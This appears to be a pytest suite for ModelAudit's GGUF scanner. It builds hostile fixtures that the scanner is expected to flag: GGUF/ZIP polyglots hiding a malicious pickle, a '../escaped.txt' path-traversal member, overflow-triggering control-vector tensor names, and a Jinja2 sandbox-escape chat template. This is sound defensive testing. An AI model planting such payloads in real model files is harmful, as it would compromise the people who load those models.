"""Comprehensive tests for the GGUF scanner."""

import hashlib
import io
import json
import os
import re
import struct
import sys
import time
import zipfile
from collections.abc import Sequence
from pathlib import Path
from types import SimpleNamespace
from typing import Any, BinaryIO

import pytest
from click.testing import CliRunner

from modelaudit.cache import get_cache_manager, reset_cache_manager
from modelaudit.cli import cli
from modelaudit.config import ModelAuditConfig, reset_config, set_config
from modelaudit.core import determine_exit_code, scan_model_directory_or_file
from modelaudit.integrations.sbom_generator import generate_sbom_pydantic
from modelaudit.rules import Severity
from modelaudit.scanners import gguf_scanner as gguf_scanner_module
from modelaudit.scanners import zip_scanner as zip_scanner_module
from modelaudit.scanners.base import DEFAULT_MAX_FILE_READ_SIZE, INCONCLUSIVE_SCAN_OUTCOME, CheckStatus, IssueSeverity
from modelaudit.scanners.gguf_scanner import (
    _GGUF_REMOTE_URL_POSITION_LIMIT,
    GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON,
    GGUF_INVALID_HEADER_REASON,
    GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON,
    GGUF_PARSE_INCONCLUSIVE_REASON,
    GGUF_SOURCE_CHANGED_REASON,
    GGUF_STRUCTURE_INCONCLUSIVE_REASON,
    GGUF_TENSOR_LIMIT_INCONCLUSIVE_REASON,
    GgufScanner,
    _with_container_owned_gguf_trailing,
)
from modelaudit.utils import _path_hardening
from tests.cache_lifecycle import IsolatedCacheManager
from tests.helpers import create_malicious_pickle, create_mock_gguf
from tests.helpers.assertions import _failed_checks
from tests.helpers.cache import single_file_metadata as _single_file_metadata


def _write_gguf_v3_header(stream: BinaryIO, *, tensor_count: int, metadata_count: int) -> None:
    stream.write(b"GGUF")
    stream.write(struct.pack("<I", 3))
    stream.write(struct.pack("<Q", tensor_count))
    stream.write(struct.pack("<Q", metadata_count))


def _write_tensor_descriptor(
    stream: BinaryIO, name: bytes, dimensions: tuple[int, ...], *, tensor_type: int, offset: int
) -> None:
    stream.write(struct.pack("<Q", len(name)))
    stream.write(name)
    stream.write(struct.pack("<I", len(dimensions)))
    for dimension in dimensions:
        stream.write(struct.pack("<Q", dimension))
    stream.write(struct.pack("<I", tensor_type))  # 0 denotes f32
    stream.write(struct.pack("<Q", offset))  # Relative to the tensor data section


def _write_minimal_gguf(path, n_kv=1, n_tensors=0, kv_key=b"test", kv_value=b"val"):
    """Create a minimal valid GGUF file for testing."""
    with open(path, "wb") as f:
        # Header
        _write_gguf_v3_header(f, tensor_count=n_tensors, metadata_count=n_kv)

        # Metadata
        if n_kv > 0:
            f.write(struct.pack("<Q", len(kv_key)))  # key length
            f.write(kv_key)  # key
            f.write(struct.pack("<I", 8))  # value type (string)
            f.write(struct.pack("<Q", len(kv_value)))  # value length
            f.write(kv_value)  # value


def _write_aligned_gguf(path: Path, alignment: int) -> None:
    with path.open("wb") as stream:
        _write_gguf_v3_header(stream, tensor_count=1, metadata_count=2)
        stream.write(_encode_gguf_string("general.alignment"))
        stream.write(struct.pack("<II", 4, alignment))
        # GGUF descriptors immediately follow metadata. ModelAudit currently expects
        # the metadata section itself to end on the declared alignment.
        stream.write(_encode_gguf_string("general.name"))
        stream.write(struct.pack("<I", 8))
        name_size = -(stream.tell() + 8) % alignment
        stream.write(_encode_gguf_string("model".ljust(name_size)))
        _write_tensor_descriptor(stream, b"weight", (8,), tensor_type=0, offset=0)
        stream.write(bytes(-stream.tell() % alignment))
        stream.write(bytes(32))


def _append_gguf_zip(
    path: Path,
    entries: dict[str, bytes],
    *,
    compression: int = zipfile.ZIP_STORED,
) -> None:
    """Append a valid ZIP archive to an existing GGUF fixture."""
    archive_bytes = io.BytesIO()
    with zipfile.ZipFile(archive_bytes, "w", compression=compression) as archive:
        for name, contents in entries.items():
            archive.writestr(name, contents)
    with path.open("ab") as handle:
        handle.write(archive_bytes.getvalue())


def _write_tensor_covered_gguf_zip(
    path: Path,
    entries: dict[str, bytes],
    *,
    declared_dimensions: tuple[int, ...] | None = None,
) -> None:
    """Create a valid GGUF whose declared tensor payload is also a ZIP archive."""
    archive_bytes = io.BytesIO()
    with zipfile.ZipFile(archive_bytes, "w") as archive:
        for name, contents in entries.items():
            archive.writestr(name, contents)
    tensor_data = archive_bytes.getvalue()
    tensor_elements = (len(tensor_data) + 3) // 4
    dimensions = declared_dimensions or (tensor_elements,)

    with path.open("wb") as handle:
        _write_gguf_v3_header(handle, tensor_count=1, metadata_count=0)

        tensor_name = b"weight"
        _write_tensor_descriptor(handle, tensor_name, dimensions, tensor_type=0, offset=0)
        handle.write(b"\0" * ((32 - (handle.tell() % 32)) % 32))
        handle.write(tensor_data.ljust(tensor_elements * 4, b"\0"))


def _write_ggml_file(path: Path, magic: bytes = b"GGML") -> None:
    """Create a GGML file or variant with custom magic."""
    with open(path, "wb") as f:
        f.write(magic)
        f.write(struct.pack("<I", 1))  # version
        f.write(b"\0" * 24)  # padding to minimum size


def _write_gguf_with_tensor_type(
    path: Path,
    tensor_type: int,
    *,
    tensor_name: bytes = b"unknown",
    dims: tuple[int, ...] = (8,),
    tensor_data_size: int = 32,
) -> None:
    _write_gguf_with_tensor_records(path, [(tensor_name, tensor_type, dims, 0)], data_size=tensor_data_size)


def _write_gguf_with_tensor_records(
    path: Path,
    records: Sequence[tuple[bytes, int, tuple[int, ...], int]],
    *,
    data_size: int,
) -> None:
    """Write (name, type, dimensions, relative offset) descriptors and a zero-filled payload."""
    with path.open("wb") as stream:
        _write_gguf_v3_header(stream, tensor_count=len(records), metadata_count=0)
        for name, tensor_type, dims, offset in records:
            _write_tensor_descriptor(stream, name, dims, tensor_type=tensor_type, offset=offset)
        stream.write(bytes(-stream.tell() % 32))
        stream.write(bytes(data_size))


def _write_gguf_string_metadata_entries(
    path: Path,
    entries: list[tuple[str, str]],
    *,
    declared_count: int | None = None,
) -> None:
    with path.open("wb") as f:
        f.write(b"GGUF")
        f.write(struct.pack("<I", 3))
        f.write(struct.pack("<Q", 0))
        f.write(struct.pack("<Q", declared_count if declared_count is not None else len(entries)))
        for key, value in entries:
            encoded_key = key.encode("utf-8")
            encoded_value = value.encode("utf-8")
            f.write(struct.pack("<Q", len(encoded_key)))
            f.write(encoded_key)
            f.write(struct.pack("<I", 8))
            f.write(struct.pack("<Q", len(encoded_value)))
            f.write(encoded_value)


def _write_gguf_raw_metadata_entries(
    path: Path,
    entries: list[tuple[str, int, bytes]],
    *,
    n_tensors: int = 0,
) -> None:
    with path.open("wb") as f:
        f.write(b"GGUF")
        f.write(struct.pack("<I", 3))
        f.write(struct.pack("<Q", n_tensors))
        f.write(struct.pack("<Q", len(entries)))
        for key, value_type, value_bytes in entries:
            encoded_key = key.encode("utf-8")
            f.write(struct.pack("<Q", len(encoded_key)))
            f.write(encoded_key)
            f.write(struct.pack("<I", value_type))
            f.write(value_bytes)


def _encode_gguf_string(value: str) -> bytes:
    encoded = value.encode("utf-8")
    return struct.pack("<Q", len(encoded)) + encoded


def _encode_gguf_array(subtype: int, values: bytes, count: int) -> bytes:
    return struct.pack("<IQ", subtype, count) + values


def _assert_inconclusive_exit2(aggregate: Any, reason: str) -> None:
    metadata = _single_file_metadata(aggregate)
    assert aggregate.success is False
    assert metadata.get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
    assert reason in metadata.get("scan_outcome_reasons", [])
    assert determine_exit_code(aggregate) == 2
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in aggregate.issues)


def _assert_no_warning_or_critical_issues(result: Any) -> None:
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def _failed_metadata_value_checks(result: Any) -> list[Any]:
    return _failed_checks(result, "Metadata Value Security Check")


def _assert_uncached_rerun_preserves_inconclusive_exit2(
    path: Path,
    cache_dir: Path,
    reason: str,
    **scan_kwargs: Any,
) -> None:
    with IsolatedCacheManager(reset_cache_manager):
        first = scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )
        second = scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )

        _assert_inconclusive_exit2(first, reason)
        _assert_inconclusive_exit2(second, reason)
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def test_large_gguf_scans_metadata_without_default_full_file_cap(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Large GGUF files should not trip a full-file read cap before header parsing."""
    path = tmp_path / "large.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    with path.open("ab") as handle:
        handle.truncate(DEFAULT_MAX_FILE_READ_SIZE + 4096)

    scanner = GgufScanner()
    monkeypatch.setattr(
        scanner,
        "calculate_file_hashes",
        lambda _path: {"md5": "0", "sha256": "0", "sha512": "0"},
    )

    result = scanner.scan(str(path))

    check_names = {check.name for check in result.checks}
    assert "File Size Limit" not in check_names
    assert result.success is True
    assert result.metadata["format"] == "gguf"
    assert result.metadata["file_size"] > DEFAULT_MAX_FILE_READ_SIZE


def test_gguf_scanner_rejects_unrelated_extension_even_with_valid_magic(tmp_path: Path) -> None:
    path = tmp_path / "model.txt"
    _write_minimal_gguf(path)
    assert not GgufScanner.can_handle(str(path))


def test_gguf_scanner_rejects_invalid_files(tmp_path: Path) -> None:
    path = tmp_path / "invalid.gguf"
    path.write_bytes(bytes(64))
    assert not GgufScanner.can_handle(str(path))
    result = scan_model_directory_or_file(str(path), cache_enabled=False)
    assert not result.success
    assert determine_exit_code(result) == 1
    assert not result.has_errors
    assert _single_file_metadata(result)["scan_outcome_reasons"] == [GGUF_INVALID_HEADER_REASON]
    rejection = next(check for check in result.checks if check.name == "File Format Recognition")
    assert rejection.details["magic_bytes"] == "00000000"
    assert rejection.rule_code == "S903"


def test_gguf_decodes_scalar_metadata(tmp_path: Path) -> None:
    path = tmp_path / "types.gguf"
    fields = [
        ("uint8", 0, b"\xff", 255),
        ("int8", 1, b"\xff", -1),
        ("uint16", 2, b"\x00\x80", 32768),
        ("int16", 3, b"\x00\x80", -32768),
        ("uint32", 4, b"\0\0\0\x80", 2**31),
        ("int32", 5, b"\0\0\0\x80", -(2**31)),
        ("float32", 6, struct.pack("<f", 1.25), 1.25),
        ("enabled", 7, b"\x01", True),
        ("disabled", 7, b"\0", False),
        ("string", 8, _encode_gguf_string("café"), "café"),
        ("uint64", 10, struct.pack("<Q", 2**63), 2**63),
        ("int64", 11, struct.pack("<q", -(2**63)), -(2**63)),
        ("float64", 12, struct.pack("<d", -0.125), -0.125),
    ]
    _write_gguf_raw_metadata_entries(path, [(key, type_id, data) for key, type_id, data, _ in fields])

    assert GgufScanner.can_handle(str(path))
    result = GgufScanner().scan(str(path))

    assert result.success
    assert result.metadata["format"] == "gguf"
    assert result.metadata["n_kv"] == len(fields)
    assert result.metadata["n_tensors"] == 0
    assert result.metadata["metadata"] == {key: expected for key, _, _, expected in fields}
    assert result.metadata["metadata"]["enabled"] is True
    assert result.metadata["metadata"]["disabled"] is False


@pytest.mark.parametrize(
    ("tensor_name", "tensor_type", "data_size", "expected_exit"),
    [
        (b"direction.536870912", 0, 32, 1),
        (b"direction. +000536870912#comment", 0, 32, 1),
        (b"direction.1", 0, 32, 0),
        (b"direction.2147483648", 0, 32, 0),
        (b"direction.536870912", 1, 16, 0),
    ],
)
def test_gguf_control_vector_overflow_cli(
    tmp_path: Path, tensor_name: bytes, tensor_type: int, data_size: int, expected_exit: int
) -> None:
    path = tmp_path / "control.gguf"
    _write_gguf_with_tensor_type(path, tensor_type, tensor_name=tensor_name, tensor_data_size=data_size)
    run = CliRunner().invoke(cli, ["scan", "--no-cache", "--format", "json", str(path)], catch_exceptions=False)
    output = json.loads(run.stdout)

    assert run.exit_code == expected_exit
    assert output["success"] is True
    findings = [issue for issue in output["issues"] if issue.get("details", {}).get("cve_id") == "CVE-2026-126974"]
    if expected_exit:
        assert len(findings) == 1
        assert findings[0]["details"]["layer_index"] == 536870912
        assert findings[0]["details"]["embedding_width"] == 8
        assert findings[0]["details"]["cwe"] == "CWE-190"
        assert findings[0]["rule_code"] == "S804"
    else:
        assert not findings


def test_gguf_non_control_tensor_prevents_control_vector_attribution(tmp_path: Path) -> None:
    path = tmp_path / "weights.gguf"
    _write_gguf_with_tensor_records(
        path, [(b"weight", 0, (8,), 0), (b"direction.536870912", 0, (8,), 32)], data_size=64
    )
    result = GgufScanner().scan(str(path))
    assert not any(check.details.get("cve_id") == "CVE-2026-126974" for check in result.checks)


@pytest.mark.parametrize("has_tensor", [False, True], ids=["zero-tensor", "one-tensor"])
def test_gguf_scanner_inspects_embedded_zip_polyglot_members(tmp_path: Path, has_tensor: bool) -> None:
    path = tmp_path / "polyglot.gguf"
    if has_tensor:
        _write_aligned_gguf(path, 32)
    else:
        _write_minimal_gguf(path, n_kv=0, n_tensors=0)

    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes(), "../escaped.txt": b"escape"})

    assert zipfile.is_zipfile(path)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    for result in (direct, aggregate):
        assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
        assert any(issue.rule_code == "S201" and "system" in issue.message.lower() for issue in result.issues), [
            (issue.rule_code, issue.message) for issue in result.issues
        ]
        assert any(issue.rule_code == "S405" and "escaped.txt" in issue.message for issue in result.issues)
    assert determine_exit_code(aggregate) == 1


def test_gguf_scanner_inspects_zip_hidden_within_attacker_controlled_alignment(tmp_path: Path) -> None:
    path = tmp_path / "high-alignment-polyglot.gguf"
    alignment = 4096
    _write_aligned_gguf(path, alignment)
    declared_end = path.stat().st_size
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    assert path.stat().st_size - declared_end < alignment

    result = GgufScanner().scan(str(path))

    assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert any(issue.rule_code == "S201" and "system" in issue.message.lower() for issue in result.issues)


def test_gguf_scanner_inspects_zip_covered_by_declared_tensor_data(tmp_path: Path) -> None:
    path = tmp_path / "tensor-covered-polyglot.gguf"
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _write_tensor_covered_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    assert zipfile.is_zipfile(path)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    for result in (direct, aggregate):
        assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
        assert any(issue.rule_code == "S201" and "system" in issue.message.lower() for issue in result.issues)
    assert determine_exit_code(aggregate) == 1


def test_gguf_scanner_inspects_zip_when_final_tensor_dimensions_are_invalid(tmp_path: Path) -> None:
    path = tmp_path / "invalid-tensor-polyglot.gguf"
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _write_tensor_covered_gguf_zip(
        path,
        {"payload.pkl": pickle_path.read_bytes()},
        declared_dimensions=(2**31 + 1,) * 512,
    )

    assert zipfile.is_zipfile(path)

    result = GgufScanner().scan(str(path))

    assert any(check.name == "Tensor Dimension Value Validation" for check in result.checks)
    assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert any(issue.rule_code == "S201" and "system" in issue.message.lower() for issue in result.issues)


@pytest.mark.parametrize(
    ("n_kv", "n_tensors"),
    [(0, GgufScanner.DEFAULT_MAX_TENSORS + 1), (GgufScanner.DEFAULT_MAX_METADATA_KEYS + 1, 0)],
    ids=["tensor-limit", "metadata-limit"],
)
def test_gguf_scanner_inspects_zip_when_header_limits_stop_parsing(
    tmp_path: Path,
    n_kv: int,
    n_tensors: int,
) -> None:
    path = tmp_path / "limited-polyglot.gguf"
    _write_minimal_gguf(path, n_kv=n_kv, n_tensors=n_tensors)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    assert zipfile.is_zipfile(path)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    for result in (direct, aggregate):
        assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
        assert any(issue.rule_code == "S201" and "system" in issue.message.lower() for issue in result.issues)
    assert determine_exit_code(aggregate) == 1


def test_gguf_scanner_flags_zero_tensor_nonpadding_trailing_content(tmp_path: Path) -> None:
    path = tmp_path / "unexpected-tail.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    with path.open("ab") as handle:
        handle.write(b"unexpected model data")

    result = GgufScanner().scan(str(path))

    assert any(
        check.name == "GGUF Trailing Content Validation"
        and check.rule_code == "S902"
        and check.severity == IssueSeverity.WARNING
        for check in result.checks
    )


def test_gguf_scanner_reports_the_effective_trailing_padding_tolerance(tmp_path: Path) -> None:
    path = tmp_path / "oversized-alignment-tail.gguf"
    alignment = GgufScanner.MAX_TRAILING_PADDING_BYTES * 2
    _write_aligned_gguf(path, alignment)
    with path.open("ab") as handle:
        handle.write(b"unexpected model data")

    result = GgufScanner().scan(str(path))

    checks = [check for check in result.checks if check.name == "GGUF Trailing Content Validation"]
    assert len(checks) == 1
    assert checks[0].details["alignment_tolerance"] == GgufScanner.MAX_TRAILING_PADDING_BYTES
    assert checks[0].details["declared_alignment"] == alignment


def test_gguf_scanner_does_not_trust_user_supplied_container_provenance(tmp_path: Path) -> None:
    path = tmp_path / "forged-provenance.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    with path.open("ab") as handle:
        handle.write(b"unexpected model data")

    result = GgufScanner(config={"_modelaudit_gguf_container_owned_trailing": True}).scan(str(path))

    assert any(
        check.name == "GGUF Trailing Content Validation" and check.severity == IssueSeverity.WARNING
        for check in result.checks
    )


def test_gguf_scanner_detects_polyglots_inside_trusted_containers(tmp_path: Path) -> None:
    path = tmp_path / "wrapped-polyglot.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    result = GgufScanner(config=_with_container_owned_gguf_trailing(None)).scan(str(path))

    assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert any(issue.rule_code == "S201" and "system" in issue.message.lower() for issue in result.issues)


def test_gguf_scanner_consumes_raw_carve_provenance_before_nested_zip_members(tmp_path: Path) -> None:
    path = tmp_path / "wrapped-nested-tail.gguf"
    nested = b"GGUF" + struct.pack("<IQQ", 3, 0, 0) + b"unexplained non-padding nested content"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    _append_gguf_zip(path, {"nested.gguf": nested})

    result = GgufScanner(config=_with_container_owned_gguf_trailing(None)).scan(str(path))

    assert any(
        check.name == "GGUF Trailing Content Validation"
        and check.severity == IssueSeverity.WARNING
        and check.location is not None
        and check.location.endswith(":nested.gguf")
        for check in result.checks
    )


@pytest.mark.parametrize("has_tensor", [False, True], ids=["zero-tensor", "one-tensor"])
def test_gguf_scanner_allows_bounded_zero_padding(tmp_path: Path, has_tensor: bool) -> None:
    path = tmp_path / "zero-padded.gguf"
    if has_tensor:
        _write_aligned_gguf(path, 32)
    else:
        _write_gguf_raw_metadata_entries(path, [("general.alignment", 4, struct.pack("<I", 32))])
    with path.open("ab") as handle:
        handle.write(b"\0" * 16)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    _assert_no_warning_or_critical_issues(direct)
    assert determine_exit_code(aggregate) == 0


def test_gguf_scanner_does_not_misclassify_invalid_zip_near_match(tmp_path: Path) -> None:
    path = tmp_path / "zip-near-match.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    with path.open("ab") as handle:
        handle.write(b"PK\x03\x04not-a-valid-archive")

    result = GgufScanner().scan(str(path))

    assert any(check.name == "GGUF Trailing Content Validation" for check in result.checks)
    assert not any(issue.rule_code == "S908" for issue in result.issues)
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_gguf_scanner_does_not_misclassify_corrupted_zip_directory_near_match(tmp_path: Path) -> None:
    path = tmp_path / "corrupted-zip-directory.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    _append_gguf_zip(path, {"first.txt": b"first", "second.txt": b"second"})
    archive_bytes = bytearray(path.read_bytes())
    eocd_offset = archive_bytes.rfind(b"PK\x05\x06")
    directory_size = int.from_bytes(archive_bytes[eocd_offset + 12 : eocd_offset + 16], "little")
    directory_start = eocd_offset - directory_size
    second_record = archive_bytes.find(b"PK\x01\x02", directory_start + 4, eocd_offset)
    assert second_record > directory_start
    archive_bytes[second_record : second_record + 4] = b"NOPE"
    path.write_bytes(archive_bytes)

    assert zipfile.is_zipfile(path)
    with pytest.raises(zipfile.BadZipFile):
        zipfile.ZipFile(path)

    result = GgufScanner().scan(str(path))

    assert _failed_checks(result, "ZIP Central Directory Preflight")
    assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert not any(issue.rule_code == "S908" for issue in result.issues)
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_gguf_scanner_keeps_corrupted_zip_directory_near_match_noncritical_when_s902_is_suppressed(
    tmp_path: Path,
) -> None:
    path = tmp_path / "suppressed-corrupted-zip-directory.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    _append_gguf_zip(path, {"first.txt": b"first", "second.txt": b"second"})
    archive_bytes = bytearray(path.read_bytes())
    eocd_offset = archive_bytes.rfind(b"PK\x05\x06")
    directory_size = int.from_bytes(archive_bytes[eocd_offset + 12 : eocd_offset + 16], "little")
    directory_start = eocd_offset - directory_size
    second_record = archive_bytes.find(b"PK\x01\x02", directory_start + 4, eocd_offset)
    assert second_record > directory_start
    archive_bytes[second_record : second_record + 4] = b"NOPE"
    path.write_bytes(archive_bytes)

    set_config(ModelAuditConfig(suppress={"S902"}))
    result = GgufScanner().scan(str(path))

    assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert not any(issue.rule_code == "S908" for issue in result.issues)
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_gguf_scanner_keeps_corrupted_zip_directory_near_match_noncritical_when_zip_is_excluded(
    tmp_path: Path,
) -> None:
    path = tmp_path / "excluded-corrupted-zip-directory.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    _append_gguf_zip(path, {"first.txt": b"first", "second.txt": b"second"})
    archive_bytes = bytearray(path.read_bytes())
    eocd_offset = archive_bytes.rfind(b"PK\x05\x06")
    directory_size = int.from_bytes(archive_bytes[eocd_offset + 12 : eocd_offset + 16], "little")
    directory_start = eocd_offset - directory_size
    second_record = archive_bytes.find(b"PK\x01\x02", directory_start + 4, eocd_offset)
    assert second_record > directory_start
    archive_bytes[second_record : second_record + 4] = b"NOPE"
    path.write_bytes(archive_bytes)

    result = GgufScanner(config={"exclude_scanners": ["zip"]}).scan(str(path))

    assert not any(issue.rule_code == "S908" for issue in result.issues)
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_gguf_scanner_keeps_outer_zip_detection_when_nested_preflight_is_suppressed(tmp_path: Path) -> None:
    path = tmp_path / "nested-corrupted-zip.gguf"
    nested = io.BytesIO()
    with zipfile.ZipFile(nested, "w") as archive:
        archive.writestr("first.txt", b"first")
        archive.writestr("second.txt", b"second")
    nested_bytes = bytearray(nested.getvalue())
    eocd_offset = nested_bytes.rfind(b"PK\x05\x06")
    directory_size = int.from_bytes(nested_bytes[eocd_offset + 12 : eocd_offset + 16], "little")
    directory_start = eocd_offset - directory_size
    second_record = nested_bytes.find(b"PK\x01\x02", directory_start + 4, eocd_offset)
    assert second_record > directory_start
    nested_bytes[second_record : second_record + 4] = b"NOPE"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    _append_gguf_zip(path, {"nested.zip": bytes(nested_bytes)})

    set_config(ModelAuditConfig(suppress={"S902"}))
    result = GgufScanner().scan(str(path))

    assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_gguf_scanner_honors_excluded_zip_scanner_for_polyglot(tmp_path: Path) -> None:
    path = tmp_path / "selected-polyglot.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    result = GgufScanner(config={"exclude_scanners": ["zip"]}).scan(str(path))

    assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert not any(issue.rule_code == "S201" for issue in result.issues)
    assert any(
        check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == "zip"
        for check in result.checks
    )


def test_gguf_polyglot_cli_blocks_malicious_nested_pickle(tmp_path: Path) -> None:
    path = tmp_path / "cli-polyglot.gguf"
    _write_minimal_gguf(path, n_kv=0, n_tensors=0)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    result = CliRunner().invoke(cli, ["scan", str(path), "--format", "json", "--no-cache"])

    assert result.exit_code == 1
    payload = json.loads(result.stdout)
    assert any(issue.get("rule_code") == "S908" for issue in payload["issues"])
    assert any(issue.get("rule_code") == "S201" for issue in payload["issues"])


def test_gguf_scanner_delegates_malicious_chat_templates_to_jinja_analysis(tmp_path: Path) -> None:
    path = create_mock_gguf(
        tmp_path / "malicious.gguf",
        metadata={"tokenizer.chat_template": "{{ ''.__class__.__mro__[1].__subclasses__() }}"},
    )

    result = GgufScanner().scan(str(path))

    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_gguf_scanner_delegates_named_chat_templates_to_jinja_analysis(tmp_path: Path) -> None:
    path = create_mock_gguf(
        tmp_path / "malicious-named-template.gguf",
        metadata={"tokenizer.chat_template.tool": "{{ ''.__class__.__mro__[1].__subclasses__() }}"},
    )

    result = GgufScanner().scan(str(path))

    assert any(
        check.details["template_location"] == "tokenizer.chat_template.tool"
        for check in _failed_checks(result, "Jinja2 Template Injection Detection")
    )


def test_gguf_scanner_keeps_benign_chat_templates_clean(tmp_path: Path) -> None:
    _assert_gguf_benign_template(
        tmp_path, ("benign.gguf"), ("{% for message in messages %}{{ message['content'] }}{% endfor %}")
    )


def test_gguf_scanner_keeps_benign_macro_chat_templates_clean(tmp_path: Path) -> None:
    _assert_gguf_benign_template(
        tmp_path, ("benign-macro.gguf"), ("{% macro render(message) %}{{ message['content'] }}{% endmacro %}")
    )


def test_gguf_scanner_detects_malicious_chat_template_hidden_by_duplicate_key(tmp_path: Path) -> None:
    path = tmp_path / "duplicate-template.gguf"
    _write_gguf_string_metadata_entries(
        path,
        [
            ("tokenizer.chat_template", "{{ ''.__class__.__mro__[1].__subclasses__() }}"),
            ("tokenizer.chat_template", "{{ message['content'] }}"),
        ],
    )

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    assert any(check.name == "GGUF Duplicate Metadata Keys" for check in direct.checks)
    assert _failed_checks(direct, "Jinja2 Template Injection Detection")
    assert determine_exit_code(aggregate) == 1


def test_gguf_scanner_duplicate_benign_chat_template_is_inconclusive_without_finding(tmp_path: Path) -> None:
    path = tmp_path / "benign-duplicate-template.gguf"
    _write_gguf_string_metadata_entries(
        path,
        [
            ("tokenizer.chat_template", "{{ message['content'] }}"),
            ("tokenizer.chat_template", "{{ message['role'] }}"),
        ],
    )

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert direct.success is False
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in direct.issues)
    _assert_inconclusive_exit2(aggregate, GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON)
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "duplicate-template-cache",
        GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON,
    )


def test_gguf_scanner_duplicate_benign_chat_template_ignores_s902_severity_override(tmp_path: Path) -> None:
    path = tmp_path / "benign-duplicate-template-severity-override.gguf"
    _write_gguf_string_metadata_entries(
        path,
        [
            ("tokenizer.chat_template", "{{ message['content'] }}"),
            ("tokenizer.chat_template", "{{ message['role'] }}"),
        ],
    )

    set_config(ModelAuditConfig(severity={"S902": Severity.CRITICAL}))
    try:
        direct = GgufScanner().scan(str(path))
        aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)
    finally:
        reset_config()

    duplicate_checks = [check for check in direct.checks if check.name == "GGUF Duplicate Metadata Keys"]
    assert len(duplicate_checks) == 1
    assert duplicate_checks[0].severity == IssueSeverity.INFO
    assert duplicate_checks[0].rule_code is None
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in direct.issues)
    assert all(issue.rule_code != "S902" for issue in direct.issues)
    _assert_inconclusive_exit2(aggregate, GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON)


